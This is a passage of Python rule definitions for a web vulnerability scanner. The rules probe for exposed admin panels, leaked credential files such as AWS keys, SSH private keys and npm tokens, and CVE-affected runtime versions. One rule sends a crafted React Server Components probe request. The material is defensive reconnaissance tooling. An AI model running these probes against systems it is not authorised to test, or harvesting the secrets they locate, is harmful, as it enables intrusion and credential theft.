        "id": "phpmyadmin", "name": "phpMyAdmin Exposed", "severity": "high",
        "path": "/phpmyadmin/", "matchers_condition": "and",
        "description": "phpMyAdmin login reachable — database management interface",
        "matchers": [
            {"type": "status", "status": [200]},
            {"type": "word", "part": "all",
             "words": ["phpmyadmin", "pma_username", "phpMyAdmin"], "condition": "or"},
            {"type": "word", "part": "body", "words": ["<html", "<form"], "condition": "or"},
        ],
    },
    {
        "id": "adminer", "name": "Adminer Exposed", "severity": "high",
        "path": "/adminer.php", "matchers_condition": "and",
        "description": "Adminer database client reachable",
        "matchers": [
            {"type": "status", "status": [200]},
            {"type": "word", "part": "body", "words": ["Adminer", "adminer.org"], "condition": "or"},
            {"type": "word", "part": "body", "words": ["login", "server"], "condition": "or"},
        ],
    },
    {
        "id": "docker-api", "name": "Docker Remote API Exposed", "severity": "critical",
        "path": "/version", "matchers_condition": "and",
        "description": "Docker Engine API reachable — full container control",
        "matchers": [
            {"type": "status", "status": [200]},
            {"type": "word", "part": "body",
             "words": ["ApiVersion", "GitCommit", "GoVersion"], "condition": "and"},
        ],
    },
    {
        "id": "kubernetes-api", "name": "Kubernetes API Exposed", "severity": "critical",
        "path": "/api/v1/namespaces", "matchers_condition": "and",
        "description": "Kubernetes API reachable — cluster enumeration possible",
        "matchers": [
            {"type": "status", "status": [200]},
            {"type": "word", "part": "body", "words": ["\"kind\"", "NamespaceList"], "condition": "and"},
        ],
    },
    {
        "id": "traefik-dashboard", "name": "Traefik Dashboard Exposed", "severity": "high",
        "path": "/dashboard/", "matchers_condition": "and",
        "description": "Traefik routing dashboard reachable",
        "matchers": [
            {"type": "status", "status": [200]},
            {"type": "word", "part": "body", "words": ["traefik", "Traefik"], "condition": "or"},
        ],
    },
    {
        "id": "grafana-panel", "name": "Grafana Login Exposed", "severity": "medium",
        "path": "/login", "matchers_condition": "and",
        "description": "Grafana reachable — check for default credentials",
        "matchers": [
            {"type": "status", "status": [200]},
            {"type": "word", "part": "all", "words": ["grafana", "Grafana"], "condition": "or"},
            {"type": "word", "part": "body", "words": ["grafana-app", "grafanaBootData", "loginForm"], "condition": "or"},
        ],
    },
    {
        "id": "rabbitmq-mgmt", "name": "RabbitMQ Management Exposed", "severity": "high",
        "path": "/api/overview", "matchers_condition": "and",
        "description": "RabbitMQ management API reachable",
        "matchers": [
            {"type": "status", "status": [200, 401]},
            {"type": "word", "part": "all", "words": ["RabbitMQ", "rabbit_version", "management"], "condition": "or"},
        ],
    },
    {
        "id": "sql-dump", "name": "SQL Dump Exposed", "severity": "critical",
        "path": "/dump.sql", "matchers_condition": "and",
        "description": "A database dump is publicly downloadable",
        "matchers": [
            {"type": "status", "status": [200]},
            {"type": "word", "part": "body",
             "words": ["CREATE TABLE", "INSERT INTO", "DROP TABLE", "-- MySQL dump"], "condition": "or"},
            {"type": "dsl", "dsl": ["not_html"]},
        ],
    },
    {
        "id": "htpasswd", "name": ".htpasswd Exposed", "severity": "critical",
        "path": "/.htpasswd", "matchers_condition": "and",
        "description": "HTTP basic-auth password hashes are publicly readable",
        "matchers": [
            {"type": "status", "status": [200]},
            {"type": "regex", "part": "body", "regex": [r"(?m)^[\w.\-]+:(\$apr1\$|\$2[aby]\$|\{SHA\}|\$1\$)"]},
        ],
    },
    {
        "id": "npm-token", "name": ".npmrc Token Exposed", "severity": "critical",
        "path": "/.npmrc", "matchers_condition": "and",
        "description": "npm registry auth token is publicly readable",
        "matchers": [
            {"type": "status", "status": [200]},
            {"type": "word", "part": "body", "words": ["_authToken", "//registry.npmjs.org/"], "condition": "or"},
            {"type": "dsl", "dsl": ["not_html"]},
        ],
    },
    {
        "id": "aws-credentials", "name": "AWS Credentials File Exposed", "severity": "critical",
        "path": "/.aws/credentials", "matchers_condition": "and",
        "description": "AWS credentials file is publicly readable",
        "matchers": [
            {"type": "status", "status": [200]},
            {"type": "word", "part": "body",
             "words": ["aws_access_key_id", "aws_secret_access_key"], "condition": "or"},
            {"type": "dsl", "dsl": ["not_html"]},
        ],
    },
    {
        "id": "ssh-private-key", "name": "SSH Private Key Exposed", "severity": "critical",
        "path": "/id_rsa", "matchers_condition": "and",
        "description": "An SSH private key is publicly downloadable",
        "matchers": [
            {"type": "status", "status": [200]},
            {"type": "word", "part": "body", "words": ["-----BEGIN", "PRIVATE KEY-----"], "condition": "and"},
        ],
    },
    {
        "id": "docker-compose", "name": "docker-compose.yml Exposed", "severity": "high",
        "path": "/docker-compose.yml", "matchers_condition": "and",
        "description": "Compose file exposes services, ports and often credentials",
        "matchers": [
            {"type": "status", "status": [200]},
            {"type": "word", "part": "body", "words": ["services:", "image:"], "condition": "and"},
            {"type": "dsl", "dsl": ["not_html"]},
        ],
    },
    {
        "id": "graphql-introspection", "name": "GraphQL Introspection Enabled", "severity": "medium",
        "path": "/graphql?query=%7B__schema%7BqueryType%7Bname%7D%7D%7D",
        "matchers_condition": "and",
        "description": "GraphQL introspection reveals the full schema",
        "matchers": [
            {"type": "status", "status": [200]},
            {"type": "word", "part": "body", "words": ["__schema", "queryType"], "condition": "and"},
            {"type": "word", "part": "header", "words": ["json"]},
        ],
    },
    {
        "id": "sonarqube", "name": "SonarQube Exposed", "severity": "medium",
        "path": "/api/system/status", "matchers_condition": "and",
        "description": "SonarQube system status reachable without auth",
        "matchers": [
            {"type": "status", "status": [200]},
            {"type": "word", "part": "body", "words": ["\"status\"", "\"version\""], "condition": "and"},
            {"type": "word", "part": "body", "words": ["UP", "STARTING", "DOWN"], "condition": "or"},
        ],
    },
    {
        "id": "wp-user-enum", "name": "WordPress User Enumeration", "severity": "medium",
        "path": "/wp-json/wp/v2/users", "matchers_condition": "and",
        "description": "WordPress REST API exposes usernames and slugs",
        "matchers": [
            {"type": "status", "status": [200]},
            {"type": "word", "part": "body", "words": ["\"slug\"", "\"id\""], "condition": "and"},
            {"type": "word", "part": "header", "words": ["json"]},
        ],
    },

    # ── php2shell (CVE-2026-109618 / CVE-2026-109619) ────────────────────
    # Two unauthenticated RCE bugs in the PHP runtime itself, fixed 2026-10-21
    # in 8.2.35 / 8.3.36 / 8.4.27 / 8.5.12. Unlike an application bug, sound
    # application code does not protect a vulnerable runtime: every PHP that
    # serves web requests is affected (php-fpm, mod_php, php-cgi, FrankenPHP,
    # LiteSpeed).
    #
    # Kumo reports this as what it is — an unpatched runtime version read from
    # the server's own headers — and goes no further. The public proof-of-concept
    # templates for this chain POST a crafted multipart body and write session
    # state on the target; that is exploitation, not reconnaissance, so none of
    # it is implemented here.
    #
    # Scope. PHP's own advisories enumerate only 8.2-8.5, because those are the
    # branches it still supports. NVD records no lower bound at all — every
    # version below 8.2.35 — and the older branches are affected in practice:
    # PHP issued source backports for 7.4, 8.0 and 8.1, and distributions
    # patched as far back as 7.2. So every branch without an entry in fixed_in
    # is treated as affected, which covers 8.1, 8.0, all of 7.x and all of 5.x.
    # min_affected only guards against a nonsense parse; PHP 4 predates the
    # affected request-handling code and is far outside any advisory.
    #
    # A version at or above its branch's fix is never reported.
    {
        "id": "php2shell-unpatched-php",
        "name": "PHP Runtime Unpatched for php2shell RCE (CVE-2026-109618/109619)",
        "severity": "high", "path": "/", "matchers_condition": "and",
        "origin": "kumo-version", "confidence": "version-inference",
        "description": (
            "The PHP version advertised by this host predates the php2shell fixes "
            "(8.2.35 / 8.3.36 / 8.4.27 / 8.5.12, released 2026-10-21). CVE-2026-109618 "
            "and CVE-2026-109619 are unauthenticated remote code execution bugs in the "
            "PHP runtime, both CVSS 9.2; application code cannot mitigate them. PHP's "
            "advisories list only 8.2-8.5 because older branches are out of support, "
            "but NVD records no lower bound and backports were issued down to 7.4, so "
            "7.x and 5.x are affected and will never receive an upstream release. "
            "CONFIRM BEFORE REPORTING: this is a version comparison against the "
            "server's own header, not an exploit attempt, and Ubuntu and RHEL backport "
            "the patch WITHOUT changing the version number — a fixed Ubuntu 24.04 "
            "php8.3 still reports 8.3.6. On those distributions check the package "
            "version (dpkg/rpm -q), not the PHP version. Debian ships the new upstream "
            "release, so there the version does change. "
            "Remediation: upgrade PHP and restart every PHP worker, including "
            "php-fpm, mod_php and any container still mapping the old binary."),
        "matchers": [
            {"type": "version", "part": "header",
             "regex": r'(?:X-Powered-By|Server):[^\r\n]*?PHP/(\d+\.\d+(?:\.\d+)?)',
             "min_affected": "5.0.0",
             "fixed_in": {"8.2": "8.2.35", "8.3": "8.3.36",
                          "8.4": "8.4.27", "8.5": "8.5.12"},
             "unfixed_branches_affected": True},
        ],
    },

    # A separate, independently true fact about the same hosts: branches up to
    # 8.1 receive no security updates from PHP at all. That is a different
    # finding from "unpatched for one CVE" and carries a different remedy
    # (migrate, not patch), so it is reported on its own rather than folded into
    # the rule above. A supported-but-unpatched host (8.2.34, say) gets only the
    # php2shell finding; an end-of-life host gets both.
    {
        "id": "php-eol-runtime",
        "name": "End-of-Life PHP Runtime (no security updates)",
        "severity": "medium", "path": "/", "matchers_condition": "and",
        "origin": "kumo-version", "confidence": "version-inference",
        "description": (
            "This host advertises a PHP branch that has reached end of life. PHP 8.1 "
            "and earlier receive no security releases, so vulnerabilities found from "
            "now on will never be fixed upstream for this runtime; php2shell "
            "(CVE-2026-109618/109619) is one current example. Some distributions "
            "backport selected fixes to end-of-life branches, which keeps the version "
            "number unchanged, so verify the package version before reporting this as "
            "unmaintained. Remediation: migrate to a supported branch (8.2 or later)."),
        "matchers": [
            {"type": "version", "part": "header",
             "regex": r'(?:X-Powered-By|Server):[^\r\n]*?PHP/(\d+\.\d+(?:\.\d+)?)',
             "min_affected": "5.0.0", "max_affected": "8.1.999",
             "unfixed_branches_affected": True},
        ],
    },
]



# ── Extended playbook: rules ported from the official nuclei-templates repo ──
# Generated from projectdiscovery/nuclei-templates (GET-only templates carrying real
# word-matcher evidence — regex matchers are deliberately not ported, see gen_rules.py).
# Every rule was then replayed against decoy responses — soft-404, WAF 403, marketing
# homepage, SPA shell, empty 200, JSON error, redirect and a generic login page — and
# any rule that fired on a decoy was discarded.

# ═══════════════════════════════════════════════════════════════
# URL-ONLY CHECKS: the 2026 "2Shell" wave and friends
# ═══════════════════════════════════════════════════════════════
# Each rule here is answerable from the outside with one benign request: a
# version read from the server's own headers or page, or (React2Shell) a
# request that makes a vulnerable server fail in a recognisable way without
# running anything. Every one was run against a lab before being added; the
# React2Shell rule against a real Next.js 15.2.2 (vulnerable) and 15.5.7
# (patched) build.
_R2S_BOUNDARY = "----WebKitFormBoundaryx8jO2oVc6SWP3Sad"
_R2S_BODY = (f"--{_R2S_BOUNDARY}\r\nContent-Disposition: form-data; name=\"1\"\r\n\r\n{{}}\r\n"
             f"--{_R2S_BOUNDARY}\r\nContent-Disposition: form-data; name=\"0\"\r\n\r\n[\"$1:a:a\"]\r\n"
             f"--{_R2S_BOUNDARY}--\r\n")

VULN_RULES_URL_ONLY = [
    {
        # Searchlight Cyber's high-fidelity check: a Server Action request whose
        # payload references a property that does not exist. A vulnerable React
        # Server Components runtime throws while resolving it and answers 500
        # with an RSC error row (E{"digest"...}); a patched one rejects the
        # unknown action ("Server action not found", 404) before resolving.
        # Nothing is executed.
        "id": "react2shell-rsc-flight", "cve": "CVE-2025-55182",
        "name": "React2Shell: React Server Components RCE (CVE-2025-55182)",
        "severity": "critical", "path": "/", "method": "POST",
        "headers": {"Next-Action": "x", "X-Nextjs-Request-Id": "b5dce965",
                    "X-Nextjs-Html-Request-Id": "SSTMXm7OJ_g0Ncx6jpQt9",
                    "Content-Type": f"multipart/form-data; boundary={_R2S_BOUNDARY}",
                    "Next-Router-State-Tree": "%5B%22%22%2C%7B%22children%22%3A%5B%22__PAGE__%22%2C%7B%7D%2Cnull%2Cnull%5D%7D%2Cnull%2Cnull%2Ctrue%5D"},
        "body": _R2S_BODY, "matchers_condition": "and", "origin": "kumo-2shell",
        "description": ("The React Server Components runtime resolved a crafted Flight reference and failed "
                        "with an RSC error row, the behaviour of versions vulnerable to React2Shell "
                        "(pre-auth RCE, CISA KEV). Fixed in Next.js 15.0.5, 15.1.9, 15.2.6, 15.3.6, 15.4.8, "
                        "15.5.7 and 16.0.7 and the matching React 19 releases. The check sends no "
                        "executable payload."),
        "matchers": [
            {"type": "status", "status": [500]},
            {"type": "word", "part": "header", "words": ["text/x-component"]},
            {"type": "word", "part": "body", "words": ['E{"digest"'], "case_sensitive": True},
        ],
    },
    {
        "id": "nginx2root-http2", "cve": "CVE-2026-123007", "requires_h2": True,
        "name": "nginx HTTP/2 memory corruption, NGINX2Root (CVE-2026-123007)",
        "severity": "high", "path": "/", "matchers_condition": "and",
        "origin": "kumo-2shell", "confidence": "version-inference",
        "description": ("The Server header advertises an nginx version in 1.9.5 to 1.31.8 and the host "
                        "negotiates HTTP/2, the two conditions for CVE-2026-123007 (flow-control memory "
                        "corruption, CVSS 4.0 9.2). Fixed in 1.30.7 and 1.31.9 (1.30.8 / 1.31.10 also fix "
                        "a later ssl_early_data bug). Debian and Ubuntu backport fixes without changing "
                        "the version, so check the package version before reporting."),
        "matchers": [
            {"type": "version", "part": "header", "regex": r'Server:[^\r\n]*?\bnginx/(\d+\.\d+\.\d+)',
             "min_affected": "1.9.5", "max_affected": "1.31.8",
             "fixed_in": {"1.30": "1.30.7", "1.31": "1.31.9"}, "unfixed_branches_affected": True},
        ],
    },
    {
        "id": "vbulletin2shell-old", "cve": "CVE-2026-137330",
        "name": "vBulletin2Shell: unauthenticated RCE (CVE-2026-137330)",
        "severity": "critical", "path": "/", "matchers_condition": "and",
        "origin": "kumo-2shell", "confidence": "version-inference",
        "description": ("The generator tag shows vBulletin older than 6.2.2. Every version before 6.2.2 "
                        "Patch Level 1 is affected by CVE-2026-137330 (PHP object injection, public "
                        "exploit), and versions before 6.2.2 also by CVE-2026-61511. Upgrade to 6.2.4 "
                        "Patch Level 1."),
        "matchers": [
            {"type": "version", "part": "body",
             "regex": r'<meta[^>]+name=["\']generator["\'][^>]+content=["\']vBulletin\s+(\d+\.\d+\.\d+)',
             "min_affected": "5.0.0", "max_affected": "6.2.1.999", "unfixed_branches_affected": True},
        ],
    },
    {
        "id": "vbulletin2shell-patchlevel", "cve": "CVE-2026-137330",
        "name": "vBulletin 6.2.2 to 6.2.4: Patch Level not visible (vBulletin2Shell)",
        "severity": "medium", "path": "/", "matchers_condition": "and",
        "origin": "kumo-2shell", "confidence": "version-inference",
        "description": ("The generator tag shows vBulletin 6.2.2, 6.2.3 or 6.2.4. Only Patch Level 1 of "
                        "these branches fixes CVE-2026-137330, and the tag does not show the patch level. "
                        "Confirm Patch Level 1 is installed."),
        "matchers": [
            {"type": "version", "part": "body",
             "regex": r'<meta[^>]+name=["\']generator["\'][^>]+content=["\']vBulletin\s+(\d+\.\d+\.\d+)',
             "min_affected": "6.2.2", "max_affected": "6.2.4", "unfixed_branches_affected": True},
        ],
    },
]

VULN_RULES_EXTENDED = [
    {
        "id": 'axiom-digitalocean-key-exposure', "name": 'DigitalOcean Key Exposure via Axiom',
        "severity": 'critical', "path": '/.axiom/accounts/do.json',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'DigitalOcean Key Exposure via Axiom (ported from nuclei template http/exposures/tokens/digitalocean/axiom-digitalocean-key-exposure.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['"do_key"', '"region"', '"provider"'], 'condition': 'or'}],
    },
    {
        "id": 'tugboat-config-exposure', "name": 'Tugboat Configuration File Exposure',
        "severity": 'critical', "path": '/.tugboat',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Tugboat Configuration File Exposure (ported from nuclei template http/exposures/tokens/digitalocean/tugboat-config-exposure.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['authentication', 'access_token', 'ssh_user'], 'condition': 'or'}],
    },
    {
        "id": 'bitbucket-auth-bypass', "name": 'Bitbucket Server > 4.8 - Authentication Bypass',
        "severity": 'critical', "path": '/admin%20/db',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Bitbucket Server > 4.8 - Authentication Bypass (ported from nuclei template http/misconfiguration/bitbucket-auth-bypass.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['<h2>Database</h2>', 'Migrate database'], 'condition': 'or'}],
    },
    {
        "id": 'getsimple-installation', "name": 'GetSimple CMS - Installer',
        "severity": 'critical', "path": '/admin/install.php',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'GetSimple CMS - Installer (ported from nuclei template http/misconfiguration/installer/getsimple-installation.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['<title>GetSimple &raquo; Installation</title>', 'PHP Version'], 'condition': 'or'}],
    },
    {
        "id": 'aem-groovyconsole', "name": 'AEM Groovy Console Discovery',
        "severity": 'critical', "path": '/groovyconsole',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'AEM Groovy Console Discovery (ported from nuclei template http/misconfiguration/aem/aem-groovyconsole.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['<title>Groovy Console</title>', 'Run Script', 'Groovy Web Console'], 'condition': 'or'}],
    },
    {
        "id": 'circarlife-installer', "name": 'CirCarLife - Installer',
        "severity": 'critical', "path": '/html/setup.html',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'CirCarLife - Installer (ported from nuclei template http/misconfiguration/installer/circarlife-setup.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['CirCarLife Scada', '<title>- setup</title>', 'Network setup', 'Modem setup', 'Security setup'], 'condition': 'or'}],
    },
    {
        "id": 'misconfigured-docker', "name": 'Docker Container - Misconfiguration Exposure',
        "severity": 'critical', "path": '/images/json',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Docker Container - Misconfiguration Exposure (ported from nuclei template http/misconfiguration/misconfigured-docker.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['"ParentId":', '"Containers":', '"Labels":'], 'condition': 'or'}],
    },
    {
        "id": 'jupyter-ipython-unauth', "name": 'Jupyter ipython - Authorization Bypass',
        "severity": 'critical', "path": '/ipython/tree',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Jupyter ipython - Authorization Bypass (ported from nuclei template http/misconfiguration/jupyter-ipython-unauth.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['ipython/static/components', 'ipython/kernelspecs'], 'condition': 'or'}],
    },
    {
        "id": 'zipline-installer', "name": 'Zipline - Installer',
        "severity": 'critical', "path": '/setup',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Zipline - Installer (ported from nuclei template http/misconfiguration/installer/zipline-installer.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['Setup Zipline', 'Configuration', 'Create a super-admin account'], 'condition': 'or'}],
    },
    {
        "id": 'wp-install', "name": 'WordPress Exposed Installation',
        "severity": 'critical', "path": '/wp-admin/install.php?step=1',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'WordPress Exposed Installation (ported from nuclei template http/misconfiguration/installer/wp-install.yaml)',
        # The "already installed" page carries this exact title, so the title
        # alone fires on every installed WordPress -- reported critical against
        # a stock 6.7.10. Reject the refusal, and require the setup form.
        "matchers": [{'type': 'status', 'status': [200]},
                     {'type': 'word', 'part': 'all', 'words': ['<title>WordPress &rsaquo; Installation</title>', 'Site Title'], 'condition': 'or'},
                     {'type': 'word', 'part': 'all', 'negative': True,
                      'words': ['already installed', 'Already Installed',
                                'clear your old database tables'], 'condition': 'or'},
                     {'type': 'word', 'part': 'body',
                      'words': ['name="weblog_title"', 'name="admin_email"', 'Information needed'],
                      'condition': 'or'}],
    },
    {
        "id": 'asus-rtn16-default-login', "name": 'ASUS RT-N16 - Default Login',
        "severity": 'high', "path": '/',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'ASUS RT-N16 - Default Login (ported from nuclei template http/default-logins/asus/asus-rtn16-default-login.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['ASUS', 'RT-N16', 'System Status', 'Network Map'], 'condition': 'or'}],
    },
    {
        "id": 'wpconfig-aws-keys', "name": 'AWS S3 keys Leak',
        "severity": 'high', "path": '/wp-config.php.bak',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'AWS S3 keys Leak (ported from nuclei template http/exposures/configs/wpconfig-aws-keys.yaml)',
        "matchers": [{'type': 'status', 'status': [200]},
                     {'type': 'word', 'part': 'all', 'words': ['access-key-id', 'secret-access-key', 'DB_NAME', 'DB_PASSWORD'], 'condition': 'or'},
                     {'type': 'dsl', 'dsl': ['not_html']}],
    },
    {
        "id": 'dockercfg-config', "name": 'Detect .dockercfg',
        "severity": 'high', "path": '/.dockercfg',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Detect .dockercfg (ported from nuclei template http/exposures/configs/dockercfg-config.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['"email":', '"auth":'], 'condition': 'or'}],
    },
    {
        "id": 'detect-drone-config', "name": 'Drone - Configuration Detection',
        "severity": 'high', "path": '/.drone.yml',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Drone - Configuration Detection (ported from nuclei template http/exposures/configs/detect-drone-config.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['kind:'], 'condition': 'or'}],
    },
    {
        "id": 'esmtprc-config', "name": 'eSMTP - Config Discovery',
        "severity": 'high', "path": '/.esmtprc',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'eSMTP - Config Discovery (ported from nuclei template http/exposures/configs/esmtprc-config.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['hostname'], 'condition': 'or'}],
    },
    {
        "id": 'ftpconfig', "name": 'Atom remote-ssh ftpconfig Exposure',
        "severity": 'high', "path": '/.ftpconfig',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Atom remote-ssh ftpconfig Exposure (ported from nuclei template http/exposures/files/ftpconfig.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['"protocol":', '"host":', '"user":', '"passphrase":'], 'condition': 'or'}],
    },
    {
        "id": 'htpasswd-detection', "name": 'Apache htpasswd Config - Detect',
        "severity": 'high', "path": '/.htpasswd',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Apache htpasswd Config - Detect (ported from nuclei template http/exposures/configs/htpasswd-detection.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': [':{SHA}', ':$apr1$', ':$2y$'], 'condition': 'or'}],
    },
    {
        "id": 'mysql-config-exposure', "name": 'MySQL Conifg - Exposure',
        "severity": 'high', "path": '/.my.cnf',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'MySQL Conifg - Exposure (ported from nuclei template http/exposures/configs/mysql-config-exposure.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['[client]'], 'condition': 'or'}],
    },
    {
        "id": 'atom-sync-remote', "name": 'Atom Synchronization Exposure',
        "severity": 'high', "path": '/.remote-sync.json',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Atom Synchronization Exposure (ported from nuclei template http/exposures/files/atom-sync-remote.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['"hostname":', '"username":', 'passphrase'], 'condition': 'or'}],
    },
    {
        "id": 's3cfg-config', "name": 'S3CFG Configuration - Detect',
        "severity": 'high', "path": '/.s3cfg',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'S3CFG Configuration - Detect (ported from nuclei template http/exposures/configs/s3cfg-config.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['access_key', 'bucket_location', 'secret_key'], 'condition': 'or'}],
    },
    {
        "id": 'rack-mini-profiler', "name": 'rack-mini-profiler - Environment Information Disclosure',
        "severity": 'high', "path": '/?pp=env',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'rack-mini-profiler - Environment Information Disclosure (ported from nuclei template http/misconfiguration/rack-mini-profiler.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['Rack Environment'], 'condition': 'or'}],
    },
    {
        "id": 'clickhouse-unauth-api', "name": 'ClickHouse API Database Interface - Improper Authorization',
        "severity": 'high', "path": '/?query=SHOW%20DATABASES',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'ClickHouse API Database Interface - Improper Authorization (ported from nuclei template http/misconfiguration/clickhouse-unauth-api.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'header', 'words': ['text/tab-separated-values']}, {'type': 'word', 'part': 'body', 'words': ['default', 'system'], 'condition': 'or'}],
    },
    {
        "id": 'manage-engine-ad-search', "name": 'Manage Engine AD Search',
        "severity": 'high', "path": '/ADSearch.cc?methodToCall=search',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Manage Engine AD Search (ported from nuclei template http/misconfiguration/manage-engine-ad-search.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['ManageEngine', 'Showing Objects Of', 'Export as', 'This search has been disabled'], 'condition': 'or'}],
    },
    {
        "id": 'unauthenticated-lansweeper', "name": 'Unauthenticated Lansweeper Instance',
        "severity": 'high', "path": '/Default.aspx',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Unauthenticated Lansweeper Instance (ported from nuclei template http/misconfiguration/unauthenticated-lansweeper.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['Main page - Lansweeper'], 'condition': 'or'}],
    },
    {
        "id": 'brickcom-camera-unauth-snapshot', "name": 'Brickcom Camera - Unauthenticated Snapshot Access',
        "severity": 'high', "path": '/ONVIF/media.cgi?action=getSnapshot',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Brickcom Camera - Unauthenticated Snapshot Access (ported from nuclei template http/misconfiguration/brickcom-camera-unauth-snapshot.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['image/jpeg'], 'condition': 'or'}],
    },
    {
        "id": 'simatic-dashboard-exposed', "name": 'Siemens SIMATIC 300 Dashboard - Exposed',
        "severity": 'high', "path": '/Portal0000.htm',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Siemens SIMATIC 300 Dashboard - Exposed (ported from nuclei template http/misconfiguration/simatic-dashboard-exposed.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['alt="Simatic S7 CP"'], 'condition': 'or'}],
    },
    {
        "id": 'rexify-config-exposure', "name": 'Rexify Configuration - Exposure',
        "severity": 'high', "path": '/Rexfile',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Rexify Configuration - Exposure (ported from nuclei template http/exposures/configs/rexify-config-exposure.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['use Rex', 'task', 'group', 'desc'], 'condition': 'or'}],
    },
    {
        "id": 'unauthorized-hp-printer', "name": 'Unauthorized HP Printer',
        "severity": 'high', "path": '/SSI/Auth/ip_snmp.htm',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Unauthorized HP Printer (ported from nuclei template http/misconfiguration/hp/unauthorized-hp-printer.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['<h1>SNMP</h1>'], 'condition': 'or'}],
    },
    {
        "id": 'connectwise-setup', "name": 'ConnectWise Setup Wizard - Exposure',
        "severity": 'high', "path": '/SetupWizard.aspx',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'ConnectWise Setup Wizard - Exposure (ported from nuclei template http/misconfiguration/installer/connectwise-setup.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['SetupWizardPage', 'ContentPanel SetupWizard'], 'condition': 'or'}],
    },
    {
        "id": 'jackett-unauth', "name": 'Jackett UI - Unauthenticated',
        "severity": 'high', "path": '/UI/Dashboard',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Jackett UI - Unauthenticated (ported from nuclei template http/misconfiguration/jackett-unauth.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['Jackett', 'API Key:'], 'condition': 'or'}],
    },
    {
        "id": 'onlyoffice-installer', "name": 'OnlyOffice Wizard Page - Exposure',
        "severity": 'high', "path": '/Wizard.aspx',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'OnlyOffice Wizard Page - Exposure (ported from nuclei template http/misconfiguration/installer/onlyoffice-installer.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['Portal Setup', 'onlyoffice'], 'condition': 'or'}],
    },
    {
        "id": 'clockwork-dashboard-exposure', "name": 'Clockwork Dashboard Exposure',
        "severity": 'high', "path": '/__clockwork/latest',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Clockwork Dashboard Exposure (ported from nuclei template http/misconfiguration/clockwork-dashboard-exposure.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['"id":', '"version":', '"method":', '"url":', '"time":'], 'condition': 'or'}],
    },
    {
        "id": 'symfony-profiler', "name": 'Symfony Profiler - Detect',
